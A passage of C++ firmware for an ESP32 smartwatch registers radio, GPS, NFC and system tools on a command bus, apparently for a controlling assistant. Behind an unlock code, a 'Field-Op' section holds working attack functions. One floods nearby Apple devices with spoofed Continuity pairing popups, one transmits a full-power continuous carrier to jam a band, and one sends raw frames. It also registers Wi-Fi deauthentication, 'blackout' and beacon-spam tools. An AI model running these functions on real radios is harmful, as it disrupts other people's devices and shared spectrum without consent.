    NimBLEClient* client = NimBLEDevice::createClient();
    NimBLEAddress addr(std::string(mac), BLE_ADDR_PUBLIC);
    if (!client->connect(addr)) {
        NimBLEDevice::deleteClient(client);
        snprintf(out, cap, "{\"ok\":false,\"error\":\"connect_failed\"}");
        return false;
    }

    String j = "{\"mac\":\"";
    j += mac;
    j += "\",\"services\":[";
    bool first = true;
    auto services = client->getServices();
    for (auto* svc : services) {
        if (!svc) continue;
        if (!first) j += ',';
        first = false;
        j += "{\"uuid\":\"";
        j += svc->getUUID().toString().c_str();
        j += "\",\"characteristics\":[";
        bool firstCh = true;
        auto chars = svc->getCharacteristics();
        for (auto* ch : chars) {
            if (!ch) continue;
            if (!firstCh) j += ',';
            firstCh = false;
            j += "{\"uuid\":\"";
            j += ch->getUUID().toString().c_str();
            j += "\",\"props\":";
            j += (ch->canRead() ? 1 : 0) | (ch->canWrite() ? 2 : 0) | (ch->canNotify() ? 4 : 0);
            j += "}";
        }
        j += "]}";
    }
    j += "]}";

    client->disconnect();
    NimBLEDevice::deleteClient(client);
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- ble.advertise: broadcast a name advert ---
static bool bleAdvertiseTool(const char* args, char* out, size_t cap) {
    if (!BleCompanion::isEnabled() || !BleCompanion::isStackRunning()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"ble_off\"}");
        return false;
    }
    char name[24] = {};
    MonarchCommandBus::getString(args, "name", name, sizeof(name));
    if (!name[0]) strncpy(name, "MONARCH", sizeof(name) - 1);

    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    adv->stop();
    NimBLEDevice::setDeviceName(name);
    adv->setName(name);
    adv->enableScanResponse(true);
    adv->start();
    snprintf(out, cap, "{\"ok\":true,\"name\":\"%s\"}", name);
    return true;
}

// --- ble.advertise_stop ---
static bool bleAdvertiseStopTool(const char*, char* out, size_t cap) {
    if (BleCompanion::isStackRunning()) {
        NimBLEDevice::getAdvertising()->stop();
    }
    snprintf(out, cap, "{\"ok\":true}");
    return true;
}

// --- ble.status ---
static bool bleStatusTool(const char*, char* out, size_t cap) {
    snprintf(out, cap, "{\"enabled\":%s,\"stack\":%s,\"connected\":%s}",
             BleCompanion::isEnabled() ? "true" : "false",
             BleCompanion::isStackRunning() ? "true" : "false",
             BleCompanion::isConnected() ? "true" : "false");
    return true;
}

// ===========================================================================
//  BLE suite — X / Field-Op
// ===========================================================================

// --- ble.spam: flood pairing popups (Apple Continuity) ---
static bool bleSpamTool(const char* args, char* out, size_t cap) {
    if (!BleCompanion::isEnabled() || !BleCompanion::isStackRunning()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"ble_off\"}");
        return false;
    }
    int count = jsonInt(args, "count", 20);
    if (count < 1) count = 1;
    if (count > 100) count = 100;

    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    adv->stop();

    // Apple Continuity: manufacturer data with Apple company ID 0x004C
    // and type 0x12 (Nearby Action) triggers pairing dialogs on Apple devices.
    int sent = 0;
    for (int i = 0; i < count; i++) {
        uint8_t payload[23];
        payload[0] = 0x4C;  // Apple company ID LSB
        payload[1] = 0x00;  // Apple company ID MSB
        payload[2] = 0x12;  // Nearby Action continuity type
        payload[3] = 0x00;  // version
        for (int j = 4; j < 23; j++) payload[j] = esp_random() & 0xFF;

        NimBLEAdvertisementData advData;
        advData.setManufacturerData(payload, sizeof(payload));
        adv->setAdvertisementData(advData);
        adv->start();
        delay(50);
        adv->stop();
        sent++;
    }

    snprintf(out, cap, "{\"ok\":true,\"sent\":%d}", sent);
    return true;
}

// --- ble.media_key: send a media HID command ---
static bool bleMediaKeyTool(const char* args, char* out, size_t cap) {
    if (!BleCompanion::isEnabled() || !BleCompanion::isConnected()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"ble_not_connected\"}");
        return false;
    }
    char cmd[16] = {};
    if (!MonarchCommandBus::getString(args, "key", cmd, sizeof(cmd))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_key\"}");
        return false;
    }
    // Valid keys: PLAY, PAUSE, NEXT, PREV, STOP, VOL_UP, VOL_DOWN, MUTE
    BleCompanion::sendMediaCommand(cmd);
    snprintf(out, cap, "{\"ok\":true,\"key\":\"%s\"}", cmd);
    return true;
}

// ===========================================================================
//  LoRa / Sub-GHz suite — PG
// ===========================================================================

// --- lora.send: send a mesh message ---
static bool loraSendTool(const char* args, char* out, size_t cap) {
    if (!RadioLoRa::isEnabled()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_off\"}");
        return false;
    }
    char msg[72] = {};
    if (!MonarchCommandBus::getString(args, "message", msg, sizeof(msg))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_message\"}");
        return false;
    }
    bool ok = RadioLoRa::sendPacket(String(msg));
    snprintf(out, cap, "{\"ok\":%s}", ok ? "true" : "false");
    return ok;
}

// --- lora.sos: send SOS beacon with position ---
static bool loraSosTool(const char*, char* out, size_t cap) {
    if (!RadioLoRa::isEnabled()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_off\"}");
        return false;
    }
    bool ok = RadioLoRa::sendSosBeacon();
    snprintf(out, cap, "{\"ok\":%s}", ok ? "true" : "false");
    return ok;
}

// --- lora.waypoint: send a position waypoint ---
static bool loraWaypointTool(const char* args, char* out, size_t cap) {
    if (!RadioLoRa::isEnabled()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_off\"}");
        return false;
    }
    char name[24] = {};
    float lat = 0, lon = 0;
    bool hasLat = jsFloat(args, "lat", &lat);
    bool hasLon = jsFloat(args, "lon", &lon);
    if (!hasLat || !hasLon) {
        if (GpsManager::hasLastFix()) {
            lat = GpsManager::latitude();
            lon = GpsManager::longitude();
        } else {
            snprintf(out, cap, "{\"ok\":false,\"error\":\"no_position\"}");
            return false;
        }
    }
    MonarchCommandBus::getString(args, "name", name, sizeof(name));
    if (!name[0]) strncpy(name, "MONARCH", sizeof(name) - 1);
    bool ok = RadioLoRa::sendWaypoint(name, (double)lat, (double)lon);
    snprintf(out, cap, "{\"ok\":%s,\"lat\":%.6f,\"lon\":%.6f}",
             ok ? "true" : "false", lat, lon);
    return ok;
}

// --- lora.spectrum: sub-GHz band survey ---
static bool loraSpectrumTool(const char*, char* out, size_t cap) {
    if (!RadioLoRa::isReady()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_not_ready\"}");
        return false;
    }
    RadioLoRa::setSpectrumScanActive(true);
    delay(300);  // let it sweep at least a few bins

    int8_t bins[LORA_SPECTRUM_BINS];
    float peakFreq = 0;
    int8_t peakDbm = 0;
    RadioLoRa::getSpectrumBins(bins, LORA_SPECTRUM_BINS, peakFreq, peakDbm);

    String j = "{\"bins\":[";
    for (int i = 0; i < LORA_SPECTRUM_BINS; i++) {
        if (i) j += ',';
        j += bins[i];
    }
    j += "],\"peak_freq_mhz\":";
    j += String(peakFreq, 1);
    j += ",\"peak_dbm\":";
    j += peakDbm;
    j += "}";

    RadioLoRa::setSpectrumScanActive(false);
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- lora.status ---
static bool loraStatusTool(const char*, char* out, size_t cap) {
    snprintf(out, cap,
             "{\"enabled\":%s,\"ready\":%s,\"tx\":%u,\"rx\":%u,\"peers\":%u,\"preset\":\"%s\"}",
             RadioLoRa::isEnabled() ? "true" : "false",
             RadioLoRa::isReady() ? "true" : "false",
             RadioLoRa::getSentCount(),
             RadioLoRa::getRecvCount(),
             RadioLoRa::getPeerCount(),
             RadioLoRa::getPresetLabel());
    return true;
}

// --- lora.inbox: last received messages ---
static bool loraInboxTool(const char*, char* out, size_t cap) {
    LoraMessage msgs[8];
    uint8_t n = RadioLoRa::getInbox(msgs, 8);
    String j = "{\"count\":";
    j += n;
    j += ",\"messages\":[";
    for (uint8_t i = 0; i < n; i++) {
        if (i) j += ',';
        j += "{\"text\":\"";
        for (const char* p = msgs[i].text; *p; p++) {
            if (*p == '"') j += "\\\"";
            else if (*p == '\\') j += "\\\\";
            else if (*p == '\n') j += "\\n";
            else j += *p;
        }
        j += "\",\"rssi\":";
        j += String(msgs[i].rssi, 0);
        j += ",\"snr\":";
        j += String(msgs[i].snr, 1);
        j += ",\"epoch\":";
        j += msgs[i].epoch;
        j += "}";
    }
    j += "]}";
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- lora.peers: known mesh peers ---
static bool loraPeersTool(const char*, char* out, size_t cap) {
    LoraPeerNode peers[16];
    uint8_t n = RadioLoRa::getPeers(peers, 16);
    String j = "{\"count\":";
    j += n;
    j += ",\"peers\":[";
    for (uint8_t i = 0; i < n; i++) {
        if (i) j += ',';
        j += "{\"name\":\"";
        j += peers[i].name;
        j += "\",\"rssi\":";
        j += String(peers[i].rssi, 0);
        j += ",\"battery\":";
        j += peers[i].batPct;
        j += ",\"has_pos\":";
        j += peers[i].hasPos ? "true" : "false";
        if (peers[i].hasPos) {
            j += ",\"lat\":";
            j += String(peers[i].lat, 6);
            j += ",\"lon\":";
            j += String(peers[i].lon, 6);
        }
        j += "}";
    }
    j += "]}";
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- lora.set_freq: change frequency ---
static bool loraSetFreqTool(const char* args, char* out, size_t cap) {
    if (!RadioLoRa::isReady()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_not_ready\"}");
        return false;
    }
    float freq = 0;
    if (!jsFloat(args, "freq", &freq)) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_freq\"}");
        return false;
    }
    radio.setFrequency(freq);
    snprintf(out, cap, "{\"ok\":true,\"freq\":%.3f}", freq);
    return true;
}

// ===========================================================================
//  LoRa / Sub-GHz suite — X / Field-Op
// ===========================================================================

// --- lora.cw_blast: transmit a CW carrier ---
static bool loraCwBlastTool(const char* args, char* out, size_t cap) {
    if (!RadioLoRa::isReady()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_not_ready\"}");
        return false;
    }
    float freq = 0;
    if (!jsFloat(args, "freq", &freq)) freq = 869.525f;
    int duration = jsonInt(args, "duration", 5);
    if (duration < 1) duration = 1;
    if (duration > 30) duration = 30;

    if (!RadioLoRa::isEnabled()) RadioLoRa::setEnabled(true);

    radio.setFrequency(freq);
    radio.setOutputPower(22);
    radio.standby();
    radio.transmitDirect();  // CW carrier

    delay(duration * 1000);

    radio.standby();
    radio.setOutputPower(20);
    RadioLoRa::setEnabled(false);

    snprintf(out, cap, "{\"ok\":true,\"freq\":%.3f,\"duration\":%d}", freq, duration);
    return true;
}

// --- lora.tx_raw: transmit raw bytes via FSK ---
static bool loraTxRawTool(const char* args, char* out, size_t cap) {
    if (!RadioLoRa::isReady()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"lora_not_ready\"}");
        return false;
    }
    char hex[256] = {};
    if (!MonarchCommandBus::getString(args, "data", hex, sizeof(hex))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_data\"}");
        return false;
    }
    int hexLen = strlen(hex);
    if (hexLen < 2 || hexLen % 2 != 0 || hexLen / 2 > 127) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"bad_data\"}");
        return false;
    }
    int dataLen = hexLen / 2;
    uint8_t data[128];
    for (int i = 0; i < dataLen; i++) {
        char byte[3] = {hex[i * 2], hex[i * 2 + 1], 0};
        data[i] = (uint8_t)strtol(byte, nullptr, 16);
    }

    if (!RadioLoRa::isEnabled()) RadioLoRa::setEnabled(true);
    radio.standby();
    radio.setOutputPower(20);
    int16_t st = radio.transmit(data, dataLen);
    bool ok = (st == RADIOLIB_ERR_NONE);

    snprintf(out, cap, "{\"ok\":%s,\"len\":%d}", ok ? "true" : "false", dataLen);
    return ok;
}

// ===========================================================================
//  GPS suite — PG
// ===========================================================================

// --- gps.status ---
static bool gpsStatusTool(const char*, char* out, size_t cap) {
    snprintf(out, cap,
             "{\"online\":%s,\"powered\":%s,\"fix\":%s,\"sats\":%u,\"search_sec\":%u}",
             GpsManager::isOnline() ? "true" : "false",
             GpsManager::isPowered() ? "true" : "false",
             GpsManager::hasFix() ? "true" : "false",
             GpsManager::satellites(),
             GpsManager::searchSeconds());
    return true;
}

// --- gps.position: current lat/lon/alt ---
static bool gpsPositionTool(const char*, char* out, size_t cap) {
    if (!GpsManager::hasLastFix()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"no_fix\"}");
        return false;
    }
    snprintf(out, cap,
             "{\"ok\":true,\"lat\":%.6f,\"lon\":%.6f,\"alt\":%.0f,\"sats\":%u}",
             GpsManager::latitude(), GpsManager::longitude(),
             GpsManager::altitudeM(), GpsManager::satellites());
    return true;
}

// --- gps.sats: satellites in view ---
static bool gpsSatsTool(const char*, char* out, size_t cap) {
    GpsSatInfo sats[16];
    uint8_t n = GpsManager::getSatellitesInView(sats, 16);
    String j = "{\"count\":";
    j += n;
    j += ",\"satellites\":[";
    for (uint8_t i = 0; i < n; i++) {
        if (i) j += ',';
        j += "{\"prn\":";
        j += sats[i].prn;
        j += ",\"azimuth\":";
        j += sats[i].azimuth;
        j += ",\"elevation\":";
        j += sats[i].elevation;
        j += ",\"snr\":";
        j += sats[i].snr;
        j += ",\"used\":";
        j += sats[i].used ? "true" : "false";
        j += "}";
    }
    j += "]}";
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- gps.request_fix: start a fix acquisition window ---
static bool gpsRequestFixTool(const char*, char* out, size_t cap) {
    GpsManager::requestFix();
    snprintf(out, cap, "{\"ok\":true}");
    return true;
}

// ===========================================================================
//  USB / HID suite — PG
// ===========================================================================

// --- usb.mode: get USB mode ---
static bool usbModeTool(const char*, char* out, size_t cap) {
    snprintf(out, cap, "{\"mode\":\"cdc\",\"vid\":\"303a\",\"pid\":\"8227\"}");
    return true;
}

// --- usb.msc: SD card status ---
static bool usbMscTool(const char*, char* out, size_t cap) {
    NavStatus st = NavEngine::status();
    snprintf(out, cap, "{\"sd_ready\":%s}", st.sdReady ? "true" : "false");
    return true;
}

// ===========================================================================
//  USB / HID suite — X / Field-Op
// ===========================================================================

// --- usb.hid_type: send keystrokes over USB HID ---
// The watch runs in TinyUSB CDC mode. USB HID requires a firmware rebuild
// with a different USB descriptor (HID instead of CDC). We report this
// honestly rather than faking it.
static bool usbHidTypeTool(const char*, char* out, size_t cap) {
    snprintf(out, cap,
             "{\"ok\":false,\"error\":\"usb_cdc_mode\","
             "\"detail\":\"Watch is in CDC mode. USB HID requires a firmware "
             "rebuild with ARDUINO_USB_MODE=1 and a HID descriptor.\"}");
    return false;
}

// ===========================================================================
//  NFC suite — PG
// ===========================================================================

// The T-Watch Ultra has an ST25R3916 NFC chip on the SPI bus. The RFAL
// stack (NFC-RFAL-fork) provides tag detection and NDEF reading.
#include "NfcManager.h"

static bool nfcScanTool(const char* args, char* out, size_t cap) {
    if (!NfcManager::isOnline()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"nfc_off\"}");
        return false;
    }
    if (NfcManager::isBusy()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"scan_busy\"}");
        return false;
    }
    NfcManager::requestScan();
    // Wait for the background task to process the discovery cycle
    unsigned long start = millis();
    while (NfcManager::isBusy() && (millis() - start) < 3000) {
        delay(10);
    }

    NfcManager::TagInfo tag;
    if (!NfcManager::getLastResult(&tag) || !tag.valid) {
        snprintf(out, cap, "{\"ok\":true,\"found\":false}");
        return true;
    }
    snprintf(out, cap,
             "{\"ok\":true,\"found\":true,\"uid\":\"%s\",\"uid_len\":%u,"
             "\"type\":\"%s\",\"tech\":\"%s\",\"ndef\":%s,\"ndef_len\":%u,"
             "\"ndef_hex\":\"%s\"}",
             tag.uid, tag.uidLen,
             tag.type, tag.techName,
             tag.hasNdef ? "true" : "false",
             tag.ndefLen,
             tag.hasNdef ? tag.ndefHex : "");
    return true;
}

// ===========================================================================
//  Audio suite — PG
// ===========================================================================

// --- audio.play: play a sound effect ---
static bool audioPlayTool(const char* args, char* out, size_t cap) {
    char sfx[16] = {};
    MonarchCommandBus::getString(args, "effect", sfx, sizeof(sfx));
    if (!sfx[0]) strncpy(sfx, "notify", sizeof(sfx) - 1);

    SoundFx fx = SFX_NOTIFY;
    if (!strcmp(sfx, "alarm")) fx = SFX_ALARM;
    else if (!strcmp(sfx, "notify")) fx = SFX_NOTIFY;
    else if (!strcmp(sfx, "boot")) fx = SFX_BOOT;
    else if (!strcmp(sfx, "click")) fx = SFX_CLICK;
    else if (!strcmp(sfx, "success")) fx = SFX_SUCCESS;
    else if (!strcmp(sfx, "chime")) fx = SFX_CHIME;
    else if (!strcmp(sfx, "sos")) fx = SFX_SOS;
    else if (!strcmp(sfx, "alert")) fx = SFX_ALERT;

    AudioEngine::playSoundFx(fx);
    snprintf(out, cap, "{\"ok\":true,\"effect\":\"%s\"}", sfx);
    return true;
}

// --- audio.tone: play a specific frequency ---
static bool audioToneTool(const char* args, char* out, size_t cap) {
    float freq = 0;
    if (!jsFloat(args, "freq", &freq)) freq = 440.0f;
    int duration = jsonInt(args, "duration", 500);
    if (duration < 50) duration = 50;
    if (duration > 5000) duration = 5000;

    AudioEngine::playTone((uint16_t)freq, (uint16_t)duration);
    snprintf(out, cap, "{\"ok\":true,\"freq\":%.0f,\"duration\":%d}", freq, duration);
    return true;
}

// ===========================================================================
//  System suite — PG
// ===========================================================================

// --- system.brightness ---
static bool sysBrightnessTool(const char* args, char* out, size_t cap) {
    int v = jsonInt(args, "value", -1);
    if (v >= 0) {
        v = constrain(v, 10, 255);
        PowerManager::setBrightness((uint8_t)v);
        SettingsStorage::get().brightness = (uint8_t)v;
        SettingsStorage::save();
    }
    snprintf(out, cap, "{\"brightness\":%d}",
             SettingsStorage::get().brightness);
    return true;
}

// --- system.haptic ---
static bool sysHapticTool(const char* args, char* out, size_t cap) {
    char pattern[16] = {};
    MonarchCommandBus::getString(args, "pattern", pattern, sizeof(pattern));
    if (!pattern[0]) strncpy(pattern, "click", sizeof(pattern) - 1);

    HapticPattern hp;
    if (!strcmp(pattern, "click")) hp = HAPTIC_CLICK;
    else if (!strcmp(pattern, "double")) hp = HAPTIC_DOUBLE_CLICK;
    else if (!strcmp(pattern, "tick")) hp = HAPTIC_TICK;
    else if (!strcmp(pattern, "success")) hp = HAPTIC_SUCCESS;
    else if (!strcmp(pattern, "alert")) hp = HAPTIC_ALERT_SHORT;
    else if (!strcmp(pattern, "alert_long")) hp = HAPTIC_ALERT_LONG;
    else if (!strcmp(pattern, "heartbeat")) hp = HAPTIC_HEARTBEAT;
    else hp = HAPTIC_CLICK;

    MotionHaptic::triggerHaptic(hp);
    snprintf(out, cap, "{\"ok\":true,\"pattern\":\"%s\"}", pattern);
    return true;
}

// --- system.reboot ---
static bool sysRebootTool(const char*, char* out, size_t cap) {
    snprintf(out, cap, "{\"ok\":true,\"action\":\"reboot\"}");
    delay(200);
    SettingsStorage::flushNow();
    ESP.restart();
    return true;
}

// --- system.info ---
static bool sysInfoTool(const char*, char* out, size_t cap) {
    const SystemSettings& s = SettingsStorage::get();
    snprintf(out, cap,
             "{\"os\":\"%s\",\"version\":\"%s\",\"build\":\"%s\","
             "\"mode\":\"%s\",\"field_op\":%s,"
             "\"battery\":%d,\"voltage\":%.2f,\"uptime\":%lu,"
             "\"heap_free\":%lu,\"psram_free\":%lu}",
             OS_NAME, OS_VERSION, OS_BUILD,
             s.opMode == OPMODE_ORCA ? "orca" : "manual",
             s.fieldOpUnlocked ? "true" : "false",
             PowerManager::getBatteryPercent(),
             PowerManager::getBatteryVoltage(),
             (unsigned long)(millis() / 1000),
             (unsigned long)ESP.getFreeHeap(),
             (unsigned long)ESP.getFreePsram());
    return true;
}

// ===========================================================================
//  Field-Op gate
// ===========================================================================

// --- field_op.unlock: arm X tools (runtime only, never persisted) ---
static bool fieldOpUnlockTool(const char* args, char* out, size_t cap) {
    char code[32] = {};
    if (!MonarchCommandBus::getString(args, "code", code, sizeof(code))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_code\"}");
        return false;
    }
    // The unlock code is the per-device AP password
    const char* apPw = CompanionServer::getApPassword();
    if (apPw && strcmp(code, apPw) == 0) {
        SettingsStorage::get().fieldOpUnlocked = true;
        nav::markDirty(nav::PG_SYSTEM);
        snprintf(out, cap, "{\"ok\":true}");
        return true;
    }
    snprintf(out, cap, "{\"ok\":false,\"error\":\"wrong_code\"}");
    return false;
}

// --- field_op.lock: disarm X tools ---
static bool fieldOpLockTool(const char*, char* out, size_t cap) {
    SettingsStorage::get().fieldOpUnlocked = false;
    nav::markDirty(nav::PG_SYSTEM);
    snprintf(out, cap, "{\"ok\":true}");
    return true;
}

// --- field_op.status ---
static bool fieldOpStatusTool(const char*, char* out, size_t cap) {
    snprintf(out, cap, "{\"unlocked\":%s}",
             SettingsStorage::get().fieldOpUnlocked ? "true" : "false");
    return true;
}

// ===========================================================================
//  Registration
// ===========================================================================
void registerMonarchTools() {
    // WiFi — PG
    MonarchCommandBus::registerTool("wifi.scan",               MonarchCommandBus::Access::PG, wifiScanTool);
    MonarchCommandBus::registerTool("wifi.results",             MonarchCommandBus::Access::PG, wifiResultsTool);
    MonarchCommandBus::registerTool("wifi.join",                MonarchCommandBus::Access::PG, wifiJoinTool);
    MonarchCommandBus::registerTool("wifi.status",               MonarchCommandBus::Access::PG, wifiStatusTool);
    MonarchCommandBus::registerTool("wifi.mac_randomize",       MonarchCommandBus::Access::PG, wifiMacRandomTool);
    MonarchCommandBus::registerTool("wifi.mac_spoof",           MonarchCommandBus::Access::PG, wifiMacSpoofTool);
    MonarchCommandBus::registerTool("wifi.promiscuous_start",   MonarchCommandBus::Access::PG, wifiPromStartTool);
    MonarchCommandBus::registerTool("wifi.promiscuous_stop",    MonarchCommandBus::Access::PG, wifiPromStopTool);
    MonarchCommandBus::registerTool("wifi.promiscuous_status",  MonarchCommandBus::Access::PG, wifiPromStatusTool);
    MonarchCommandBus::registerTool("wifi.ntp_sync",            MonarchCommandBus::Access::PG, wifiNtpTool);
    MonarchCommandBus::registerTool("wifi.ap_start",            MonarchCommandBus::Access::PG, wifiApStartTool);
    MonarchCommandBus::registerTool("wifi.ap_stop",             MonarchCommandBus::Access::PG, wifiApStopTool);
    MonarchCommandBus::registerTool("wifi.ap_status",           MonarchCommandBus::Access::PG, wifiApStatusTool);
    MonarchCommandBus::registerTool("wifi.channel_set",         MonarchCommandBus::Access::PG, wifiChannelSetTool);

    // WiFi — X / Field-Op
    MonarchCommandBus::registerTool("wifi.deauth",              MonarchCommandBus::Access::FieldOp, wifiDeauthTool);
    MonarchCommandBus::registerTool("wifi.blackout",            MonarchCommandBus::Access::FieldOp, wifiBlackoutTool);
    MonarchCommandBus::registerTool("wifi.beacon_spam",         MonarchCommandBus::Access::FieldOp, wifiBeaconSpamTool);
    MonarchCommandBus::registerTool("wifi.raw_tx",              MonarchCommandBus::Access::FieldOp, wifiRawTxTool);

    // On-LAN — PG
    MonarchCommandBus::registerTool("lan.host_discovery",       MonarchCommandBus::Access::PG, lanHostDiscoveryTool);
    MonarchCommandBus::registerTool("lan.port_scan",            MonarchCommandBus::Access::PG, lanPortScanTool);
    MonarchCommandBus::registerTool("lan.dns_lookup",           MonarchCommandBus::Access::PG, lanDnsTool);
    MonarchCommandBus::registerTool("lan.traceroute",           MonarchCommandBus::Access::PG, lanTracerouteTool);
    MonarchCommandBus::registerTool("lan.http_recon",           MonarchCommandBus::Access::PG, lanHttpReconTool);
    MonarchCommandBus::registerTool("lan.netcat",               MonarchCommandBus::Access::PG, lanNetcatTool);

    // BLE — PG
    MonarchCommandBus::registerTool("ble.scan",                 MonarchCommandBus::Access::PG, bleScanTool);
    MonarchCommandBus::registerTool("ble.gatt_explore",         MonarchCommandBus::Access::PG, bleGattTool);
    MonarchCommandBus::registerTool("ble.advertise",            MonarchCommandBus::Access::PG, bleAdvertiseTool);
    MonarchCommandBus::registerTool("ble.advertise_stop",       MonarchCommandBus::Access::PG, bleAdvertiseStopTool);
    MonarchCommandBus::registerTool("ble.status",               MonarchCommandBus::Access::PG, bleStatusTool);

    // BLE — X / Field-Op
    MonarchCommandBus::registerTool("ble.spam",                 MonarchCommandBus::Access::FieldOp, bleSpamTool);
    MonarchCommandBus::registerTool("ble.media_key",            MonarchCommandBus::Access::FieldOp, bleMediaKeyTool);

    // LoRa — PG
    MonarchCommandBus::registerTool("lora.send",                MonarchCommandBus::Access::PG, loraSendTool);
    MonarchCommandBus::registerTool("lora.sos",                 MonarchCommandBus::Access::PG, loraSosTool);
    MonarchCommandBus::registerTool("lora.waypoint",            MonarchCommandBus::Access::PG, loraWaypointTool);
    MonarchCommandBus::registerTool("lora.spectrum",            MonarchCommandBus::Access::PG, loraSpectrumTool);
    MonarchCommandBus::registerTool("lora.status",             MonarchCommandBus::Access::PG, loraStatusTool);
    MonarchCommandBus::registerTool("lora.inbox",               MonarchCommandBus::Access::PG, loraInboxTool);
    MonarchCommandBus::registerTool("lora.peers",              MonarchCommandBus::Access::PG, loraPeersTool);
    MonarchCommandBus::registerTool("lora.set_freq",           MonarchCommandBus::Access::PG, loraSetFreqTool);

    // LoRa — X / Field-Op
    MonarchCommandBus::registerTool("lora.cw_blast",            MonarchCommandBus::Access::FieldOp, loraCwBlastTool);
    MonarchCommandBus::registerTool("lora.tx_raw",             MonarchCommandBus::Access::FieldOp, loraTxRawTool);

    // GPS — PG
    MonarchCommandBus::registerTool("gps.status",               MonarchCommandBus::Access::PG, gpsStatusTool);
    MonarchCommandBus::registerTool("gps.position",             MonarchCommandBus::Access::PG, gpsPositionTool);
    MonarchCommandBus::registerTool("gps.sats",                 MonarchCommandBus::Access::PG, gpsSatsTool);
    MonarchCommandBus::registerTool("gps.request_fix",          MonarchCommandBus::Access::PG, gpsRequestFixTool);

    // USB — PG
    MonarchCommandBus::registerTool("usb.mode",                 MonarchCommandBus::Access::PG, usbModeTool);
    MonarchCommandBus::registerTool("usb.msc",                  MonarchCommandBus::Access::PG, usbMscTool);

    // USB — X / Field-Op
    MonarchCommandBus::registerTool("usb.hid_type",             MonarchCommandBus::Access::FieldOp, usbHidTypeTool);

    // NFC — PG (honest: chip powered, RFAL not ported)
    MonarchCommandBus::registerTool("nfc.scan",                 MonarchCommandBus::Access::PG, nfcScanTool);

    // Audio — PG
    MonarchCommandBus::registerTool("audio.play",               MonarchCommandBus::Access::PG, audioPlayTool);
    MonarchCommandBus::registerTool("audio.tone",               MonarchCommandBus::Access::PG, audioToneTool);

    // System — PG
    MonarchCommandBus::registerTool("system.brightness",       MonarchCommandBus::Access::PG, sysBrightnessTool);
    MonarchCommandBus::registerTool("system.haptic",            MonarchCommandBus::Access::PG, sysHapticTool);
    MonarchCommandBus::registerTool("system.info",              MonarchCommandBus::Access::PG, sysInfoTool);
    MonarchCommandBus::registerTool("system.reboot",            MonarchCommandBus::Access::PG, sysRebootTool);

    // Field-Op gate — PG
    MonarchCommandBus::registerTool("field_op.unlock",          MonarchCommandBus::Access::PG, fieldOpUnlockTool);
    MonarchCommandBus::registerTool("field_op.lock",            MonarchCommandBus::Access::PG, fieldOpLockTool);
    MonarchCommandBus::registerTool("field_op.status",          MonarchCommandBus::Access::PG, fieldOpStatusTool);

    Serial.println("[MONARCH] Registered all field-op tools on the command bus");
}
